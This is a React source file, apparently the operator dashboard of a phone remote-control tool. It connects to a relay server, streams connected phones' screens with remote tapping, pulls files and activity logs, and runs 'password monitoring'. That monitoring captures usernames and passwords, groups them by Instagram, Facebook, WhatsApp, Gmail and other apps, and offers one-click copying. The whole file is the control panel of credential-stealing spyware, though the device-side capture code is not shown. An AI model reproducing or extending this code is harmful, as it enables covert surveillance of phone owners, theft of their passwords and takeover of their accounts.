import React, { useState, useEffect } from 'react';
import io from 'socket.io-client';
import './App.css';

// Server URL - change this to your server URL
// IMPORTANT: Use Cloudflare Tunnel URL (NOT Cloudflare Pages URL)
// For local: 'http://localhost:3000'
// For production: Use your Cloudflare Tunnel URL (e.g., https://xxxx.trycloudflare.com)
// Server URL - Update this after deploying to Render
// After deployment, replace with: https://phone-remote-server.onrender.com
const SERVER_URL = process.env.VITE_SERVER_URL || 'https://phone-remote-server.onrender.com';

function App() {
  const [socket, setSocket] = useState(null);
  const [devices, setDevices] = useState([]);
  const [selectedDevice, setSelectedDevice] = useState(null);
  const [screenImage, setScreenImage] = useState(null);
  const [screenTimestamp, setScreenTimestamp] = useState(null);
  const [isScreenSharing, setIsScreenSharing] = useState(false);
  const [activities, setActivities] = useState([]);
  const [files, setFiles] = useState([]);
  const [passwords, setPasswords] = useState([]);
  const [filteredPasswords, setFilteredPasswords] = useState([]);
  const [activeTab, setActiveTab] = useState('screen'); // 'screen', 'passwords', 'files', 'activity'
  const [passwordFilter, setPasswordFilter] = useState('all');
  const [serverUrl, setServerUrl] = useState(() => {
    // Try to get from localStorage first
    const saved = localStorage.getItem('serverUrl');
    if (saved && saved !== 'https://xxxx.trycloudflare.com') {
      return saved;
    }
    // If on Cloudflare Pages, use tunnel URL from env or default
    if (window.location.hostname.includes('pages.dev')) {
      // Dashboard is on Cloudflare Pages, connect to server via tunnel URL
      return SERVER_URL; // Use tunnel URL from constant
    }
    // If on localhost or tunnel, use current origin (server is same as dashboard)
    return window.location.origin;
  });
  const [connectionStatus, setConnectionStatus] = useState('connecting');

  useEffect(() => {
    // Use serverUrl state or fallback to SERVER_URL constant
    const actualServerUrl = serverUrl || SERVER_URL;
    console.log('Connecting to server:', actualServerUrl);
    console.log('Dashboard location:', window.location.hostname);
    
    const newSocket = io(actualServerUrl, {
      transports: ['websocket', 'polling'], // Support both for Cloudflare Tunnel
      timeout: 20000, // Increase timeout for tunnel
      reconnection: true,
      reconnectionAttempts: Infinity,
      reconnectionDelay: 1000,
    });
    setSocket(newSocket);

    newSocket.on('connect', () => {
      console.log('✅ Connected to server');
      setConnectionStatus('connected');
    });

    newSocket.on('disconnect', () => {
      console.log('❌ Disconnected from server');
      setConnectionStatus('disconnected');
    });

    newSocket.on('connect_error', (error) => {
      console.error('❌ Connection error:', error);
      setConnectionStatus('error');
    });

    newSocket.on('device-update', (deviceList) => {
      setDevices(deviceList);
    });

    newSocket.on('screen-update', (data) => {
      if (data.deviceId === selectedDevice?.id) {
        if (data.image) {
          setScreenImage(data.image);
          setScreenTimestamp(new Date(data.timestamp).toLocaleTimeString());
          setIsScreenSharing(true);
        }
      }
    });

    newSocket.on('new-activity', (log) => {
      setActivities(prev => [log, ...prev].slice(0, 100));
    });

    newSocket.on('file-list-update', (data) => {
      setFiles(data.files || []);
    });

    newSocket.on('password-list-update', (data) => {
      const passwordList = data.passwords || [];
      setPasswords(passwordList);
      // Update filtered passwords
      if (passwordFilter === 'all') {
        setFilteredPasswords(passwordList);
      } else {
        setFilteredPasswords(passwordList.filter(p => 
          p.app && p.app.toLowerCase().includes(passwordFilter.toLowerCase())
        ));
      }
    });

    newSocket.on('new-password', (data) => {
      const newPwd = data.password || data;
      setPasswords(prev => {
        const updated = [newPwd, ...prev];
        // Update filtered passwords
        if (passwordFilter === 'all' || 
            (newPwd.app && newPwd.app.toLowerCase().includes(passwordFilter.toLowerCase()))) {
          setFilteredPasswords(prevFiltered => [newPwd, ...prevFiltered]);
        }
        return updated;
      });
    });

    return () => newSocket.close();
  }, [selectedDevice, passwordFilter]);

  const sendCommand = (command, data = {}) => {
    if (socket && selectedDevice) {
      socket.emit('command', {
        deviceId: selectedDevice.id,
        command,
        data
      });
    }
  };

  const startScreenCapture = () => {
    sendCommand('start_screen_capture');
  };

  const stopScreenCapture = () => {
    sendCommand('stop_screen_capture');
    setScreenImage(null);
    setIsScreenSharing(false);
    setScreenTimestamp(null);
  };

  const getFileList = () => {
    sendCommand('get_file_list');
  };

  const getActivityLog = () => {
    sendCommand('get_activity_log');
  };

  const getPasswords = () => {
    sendCommand('get_passwords');
  };

  const startPasswordMonitoring = () => {
    sendCommand('start_password_monitoring');
  };

  const stopPasswordMonitoring = () => {
    sendCommand('stop_password_monitoring');
  };

  const filterPasswords = (app) => {
    setPasswordFilter(app);
    if (app === 'all') {
      setFilteredPasswords(passwords);
    } else {
      setFilteredPasswords(passwords.filter(p => 
        p.app && p.app.toLowerCase().includes(app.toLowerCase())
      ));
    }
  };

  // Group passwords by app
  const groupPasswordsByApp = (passwordList) => {
    const grouped = {};
    passwordList.forEach(pwd => {
      const appName = pwd.app || 'Other Apps';
      if (!grouped[appName]) {
        grouped[appName] = [];
      }
      grouped[appName].push(pwd);
    });
    return grouped;
  };

  // Get app icon/emoji
  const getAppIcon = (appName) => {
    if (!appName) return '📱';
    const app = appName.toLowerCase();
    if (app.includes('instagram')) return '📷';
    if (app.includes('facebook')) return '👥';
    if (app.includes('whatsapp')) return '💬';
    if (app.includes('snapchat')) return '👻';
    if (app.includes('twitter') || app.includes('x.com')) return '🐦';
    if (app.includes('gmail') || app.includes('google')) return '📧';
    if (app.includes('youtube')) return '📺';
    if (app.includes('tiktok')) return '🎵';
    if (app.includes('telegram')) return '✈️';
    if (app.includes('linkedin')) return '💼';
    if (app.includes('reddit')) return '🤖';
    if (app.includes('discord')) return '💬';
    return '📱';
  };

  // Get app color
  const getAppColor = (appName) => {
    if (!appName) return '#4CAF50';
    const app = appName.toLowerCase();
    if (app.includes('instagram')) return '#E4405F';
    if (app.includes('facebook')) return '#1877F2';
    if (app.includes('whatsapp')) return '#25D366';
    if (app.includes('snapchat')) return '#FFFC00';
    if (app.includes('twitter') || app.includes('x.com')) return '#1DA1F2';
    if (app.includes('gmail') || app.includes('google')) return '#EA4335';
    if (app.includes('youtube')) return '#FF0000';
    if (app.includes('tiktok')) return '#000000';
    if (app.includes('telegram')) return '#0088cc';
    if (app.includes('linkedin')) return '#0077B5';
    if (app.includes('reddit')) return '#FF4500';
    if (app.includes('discord')) return '#5865F2';
    return '#4CAF50';
  };

  const copyToClipboard = (text) => {
    navigator.clipboard.writeText(text).then(() => {
      alert('Password copied to clipboard!');
    });
  };

  const handleScreenClick = (event) => {
    if (screenImage && selectedDevice) {
      const img = event.target;
      const rect = img.getBoundingClientRect();
      const x = event.clientX - rect.left;
      const y = event.clientY - rect.top;
      
      // Scale coordinates to actual screen size
      const scaleX = img.naturalWidth / rect.width;
      const scaleY = img.naturalHeight / rect.height;
      
      const actualX = Math.floor(x * scaleX);
      const actualY = Math.floor(y * scaleY);
      
      sendCommand('tap', { x: actualX, y: actualY });
    }
  };

  const handleServerUrlChange = (e) => {
    const newUrl = e.target.value;
    setServerUrl(newUrl);
    localStorage.setItem('serverUrl', newUrl);
    // Reconnect with new URL
    if (socket) {
      socket.disconnect();
    }
    window.location.reload();
  };

  return (
    <div className="app">
      <header className="header">
        <h1>📱 Phone Remote Control</h1>
        <div style={{ display: 'flex', alignItems: 'center', gap: '10px', marginTop: '10px' }}>
          <span style={{ 
            fontSize: '12px', 
            color: connectionStatus === 'connected' ? '#4CAF50' : connectionStatus === 'error' ? '#ff4444' : '#ffaa00',
            fontWeight: 'bold'
          }}>
            {connectionStatus === 'connected' ? '🟢 Connected' : connectionStatus === 'error' ? '🔴 Connection Error' : '🟡 Connecting...'}
          </span>
          {window.location.hostname.includes('pages.dev') && (
            <input
              type="text"
              placeholder="Enter Tunnel URL (e.g., https://xxx.trycloudflare.com)"
              value={serverUrl}
              onChange={handleServerUrlChange}
              style={{
                padding: '5px 10px',
                fontSize: '12px',
                borderRadius: '4px',
                border: '1px solid #333',
                backgroundColor: '#1a1a1a',
                color: '#fff',
                width: '300px'
              }}
            />
          )}
        </div>
      </header>

      <div className="container">
        <div className="sidebar">
          <h2>Connected Devices</h2>
          {devices.length === 0 ? (
            <p>No devices connected</p>
          ) : (
            devices.map(device => (
              <div
                key={device.id}
                className={`device-card ${selectedDevice?.id === device.id ? 'selected' : ''}`}
                onClick={() => setSelectedDevice(device)}
              >
                <h3>{device.name}</h3>
                <p>{device.online ? '🟢 Online' : '🔴 Offline'}</p>
              </div>
            ))
          )}
        </div>

        <div className="main-content">
          {selectedDevice ? (
            <>
              <div className="tabs">
                <button 
                  className={activeTab === 'screen' ? 'active' : ''}
                  onClick={() => setActiveTab('screen')}
                >
                  📱 Screen
                </button>
                <button 
                  className={activeTab === 'passwords' ? 'active' : ''}
                  onClick={() => setActiveTab('passwords')}
                >
                  🔐 Passwords
                </button>
                <button 
                  className={activeTab === 'activity' ? 'active' : ''}
                  onClick={() => setActiveTab('activity')}
                >
                  📊 Activity
                </button>
                <button 
                  className={activeTab === 'files' ? 'active' : ''}
                  onClick={() => setActiveTab('files')}
                >
                  📁 Files
                </button>
              </div>

              {activeTab === 'screen' && (
                <>
                  <div className="controls">
                    <button onClick={startScreenCapture}>Start Screen Share</button>
                    <button onClick={stopScreenCapture}>Stop Screen Share</button>
                    <button onClick={getFileList}>Get Files</button>
                    <button onClick={getActivityLog}>Get Activity Log</button>
                  </div>

                  <div className="screen-viewer">
                    <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '10px' }}>
                      <h2>📱 Live Screen View (Click to Control)</h2>
                      {isScreenSharing && (
                        <div style={{ display: 'flex', alignItems: 'center', gap: '10px' }}>
                          <span style={{ 
                            width: '10px', 
                            height: '10px', 
                            borderRadius: '50%', 
                            backgroundColor: '#4CAF50',
                            animation: 'pulse 2s infinite'
                          }}></span>
                          <span style={{ color: '#4CAF50', fontWeight: 'bold' }}>LIVE</span>
                          {screenTimestamp && (
                            <span style={{ color: '#888', fontSize: '12px' }}>
                              Last update: {screenTimestamp}
                            </span>
                          )}
                        </div>
                      )}
                    </div>
                    {screenImage ? (
                      <div style={{ position: 'relative' }}>
                        <img 
                          src={`data:image/png;base64,${screenImage}`} 
                          alt="Phone Screen" 
                          onClick={handleScreenClick}
                          style={{ 
                            maxWidth: '100%', 
                            border: '2px solid #4CAF50',
                            borderRadius: '8px',
                            boxShadow: '0 4px 8px rgba(0,0,0,0.3)',
                            cursor: 'pointer'
                          }} 
                        />
                        {isScreenSharing && (
                          <div style={{
                            position: 'absolute',
                            top: '10px',
                            right: '10px',
                            backgroundColor: 'rgba(76, 175, 80, 0.9)',
                            color: 'white',
                            padding: '5px 10px',
                            borderRadius: '5px',
                            fontSize: '12px',
                            fontWeight: 'bold'
                          }}>
                            REC
                          </div>
                        )}
                        <div style={{
                          position: 'absolute',
                          bottom: '10px',
                          left: '10px',
                          backgroundColor: 'rgba(0, 0, 0, 0.7)',
                          color: 'white',
                          padding: '5px 10px',
                          borderRadius: '5px',
                          fontSize: '12px'
                        }}>
                          Click on screen to tap
                        </div>
                      </div>
                    ) : (
                      <div style={{ 
                        padding: '40px', 
                        textAlign: 'center', 
                        backgroundColor: '#1a1a1a',
                        borderRadius: '8px',
                        border: '2px dashed #444'
                      }}>
                        <p style={{ color: '#888', fontSize: '16px' }}>
                          {isScreenSharing ? 'Waiting for screen data...' : 'No screen data. Click "Start Screen Share" to view phone screen'}
                        </p>
                      </div>
                    )}
                  </div>
                </>
              )}

              {activeTab === 'passwords' && (
                <div className="passwords-section">
                  <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '20px' }}>
                    <h2>🔐 Saved Passwords ({passwords.length})</h2>
                    <div>
                      <button onClick={getPasswords} style={{ marginRight: '10px' }}>🔄 Refresh</button>
                      <button onClick={startPasswordMonitoring}>▶️ Start Monitoring</button>
                      <button onClick={stopPasswordMonitoring} style={{ marginLeft: '10px' }}>⏹️ Stop Monitoring</button>
                    </div>
                  </div>

                  <div className="password-filters">
                    <button 
                      onClick={() => filterPasswords('all')}
                      style={{ backgroundColor: passwordFilter === 'all' ? '#0066cc' : '#333' }}
                    >
                      All ({passwords.length})
                    </button>
                    <button 
                      onClick={() => filterPasswords('instagram')}
                      style={{ backgroundColor: passwordFilter === 'instagram' ? '#E4405F' : '#333' }}
                    >
                      📷 Instagram
                    </button>
                    <button 
                      onClick={() => filterPasswords('facebook')}
                      style={{ backgroundColor: passwordFilter === 'facebook' ? '#1877F2' : '#333' }}
                    >
                      👥 Facebook
                    </button>
                    <button 
                      onClick={() => filterPasswords('whatsapp')}
                      style={{ backgroundColor: passwordFilter === 'whatsapp' ? '#25D366' : '#333' }}
                    >
                      💬 WhatsApp
                    </button>
                    <button 
                      onClick={() => filterPasswords('snapchat')}
                      style={{ backgroundColor: passwordFilter === 'snapchat' ? '#FFFC00' : '#333', color: passwordFilter === 'snapchat' ? '#000' : '#fff' }}
                    >
                      👻 Snapchat
                    </button>
                    <button 
                      onClick={() => filterPasswords('gmail')}
                      style={{ backgroundColor: passwordFilter === 'gmail' ? '#EA4335' : '#333' }}
                    >
                      📧 Gmail
                    </button>
                    <button 
                      onClick={() => filterPasswords('twitter')}
                      style={{ backgroundColor: passwordFilter === 'twitter' ? '#1DA1F2' : '#333' }}
                    >
                      🐦 Twitter/X
                    </button>
                    <button 
                      onClick={() => filterPasswords('youtube')}
                      style={{ backgroundColor: passwordFilter === 'youtube' ? '#FF0000' : '#333' }}
                    >
                      📺 YouTube
                    </button>
                  </div>

                  <div className="passwords-container">
                    {passwords.length === 0 ? (
                      <p style={{ color: '#888', textAlign: 'center', padding: '40px' }}>
                        No passwords found. Start monitoring to capture passwords.
                      </p>
                    ) : (
                      (() => {
                        const displayPasswords = passwordFilter === 'all' ? passwords : filteredPasswords;
                        const grouped = groupPasswordsByApp(displayPasswords);
                        const appNames = Object.keys(grouped).sort();
                        
                        return appNames.map((appName) => {
                          const appPasswords = grouped[appName];
                          const appColor = getAppColor(appName);
                          const appIcon = getAppIcon(appName);
                          
                          return (
                            <div key={appName} style={{ marginBottom: '30px' }}>
                              <div style={{
                                display: 'flex',
                                alignItems: 'center',
                                gap: '10px',
                                marginBottom: '15px',
                                padding: '10px 15px',
                                backgroundColor: appColor,
                                borderRadius: '8px',
                                borderLeft: '5px solid',
                                borderLeftColor: appColor
                              }}>
                                <span style={{ fontSize: '24px' }}>{appIcon}</span>
                                <h3 style={{ 
                                  color: '#fff', 
                                  margin: 0,
                                  fontSize: '18px',
                                  fontWeight: 'bold'
                                }}>
                                  {appName}
                                </h3>
                                <span style={{ 
                                  color: '#fff', 
                                  fontSize: '14px',
                                  marginLeft: 'auto',
                                  backgroundColor: 'rgba(0,0,0,0.2)',
                                  padding: '4px 10px',
                                  borderRadius: '12px'
                                }}>
                                  {appPasswords.length} password{appPasswords.length > 1 ? 's' : ''}
                                </span>
                              </div>
                              
                              <div style={{ paddingLeft: '20px' }}>
                                {appPasswords.map((pwd, idx) => (
                                  <div key={idx} className="password-item" style={{
                                    borderLeftColor: appColor,
                                    marginBottom: '12px'
                                  }}>
                                    <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'start' }}>
                                      <div style={{ flex: 1 }}>
                                        <div style={{ 
                                          display: 'flex', 
                                          alignItems: 'center', 
                                          gap: '8px',
                                          marginBottom: '8px'
                                        }}>
                                          <span style={{ fontSize: '16px' }}>👤</span>
                                          <p style={{ color: '#fff', margin: 0, fontSize: '14px' }}>
                                            <strong>Username:</strong> {pwd.username || 'N/A'}
                                          </p>
                                        </div>
                                        <div style={{ 
                                          display: 'flex', 
                                          alignItems: 'center', 
                                          gap: '8px',
                                          marginBottom: '8px'
                                        }}>
                                          <span style={{ fontSize: '16px' }}>🔑</span>
                                          <p style={{ color: '#fff', margin: 0, fontSize: '14px' }}>
                                            <strong>Password:</strong> 
                                            <span style={{ 
                                              fontFamily: 'monospace',
                                              backgroundColor: '#1a1a1a',
                                              padding: '4px 10px',
                                              borderRadius: '4px',
                                              marginLeft: '10px',
                                              fontSize: '13px',
                                              color: '#4CAF50'
                                            }}>
                                              {pwd.password || '****'}
                                            </span>
                                          </p>
                                        </div>
                                        <p style={{ color: '#888', fontSize: '11px', margin: 0 }}>
                                          📅 Saved: {new Date(pwd.timestamp).toLocaleString()}
                                        </p>
                                      </div>
                                      <button 
                                        onClick={() => copyToClipboard(pwd.password)}
                                        style={{
                                          padding: '8px 15px',
                                          backgroundColor: appColor,
                                          color: 'white',
                                          border: 'none',
                                          borderRadius: '5px',
                                          cursor: 'pointer',
                                          fontSize: '12px',
                                          fontWeight: 'bold',
                                          marginLeft: '15px'
                                        }}
                                      >
                                        📋 Copy
                                      </button>
                                    </div>
                                  </div>
                                ))}
                              </div>
                            </div>
                          );
                        });
                      })()
                    )}
                  </div>
                </div>
              )}

              {activeTab === 'activity' && (
                <div className="activity-log">
                  <h2>Activity Log</h2>
                  <div className="log-container">
                    {activities.length === 0 ? (
                      <p style={{ color: '#888', textAlign: 'center', padding: '20px' }}>
                        No activity logs. Click "Get Activity Log" to fetch.
                      </p>
                    ) : (
                      activities.map((activity, idx) => (
                        <div key={idx} className="log-entry">
                          <pre>{JSON.stringify(activity, null, 2)}</pre>
                        </div>
                      ))
                    )}
                  </div>
                </div>
              )}

              {activeTab === 'files' && (
                <div className="file-list">
                  <h2>Files</h2>
                  <div className="files-container">
                    {files.length === 0 ? (
                      <p style={{ color: '#888', textAlign: 'center', padding: '20px' }}>
                        No files. Click "Get Files" to fetch.
                      </p>
                    ) : (
                      files.map((file, idx) => (
                        <div key={idx} className="file-item">
                          <strong>{file.name}</strong>
                          <span>{file.size} bytes</span>
                        </div>
                      ))
                    )}
                  </div>
                </div>
              )}
            </>
          ) : (
            <p>Select a device to start</p>
          )}
        </div>
      </div>
    </div>
  );
}

export default App;


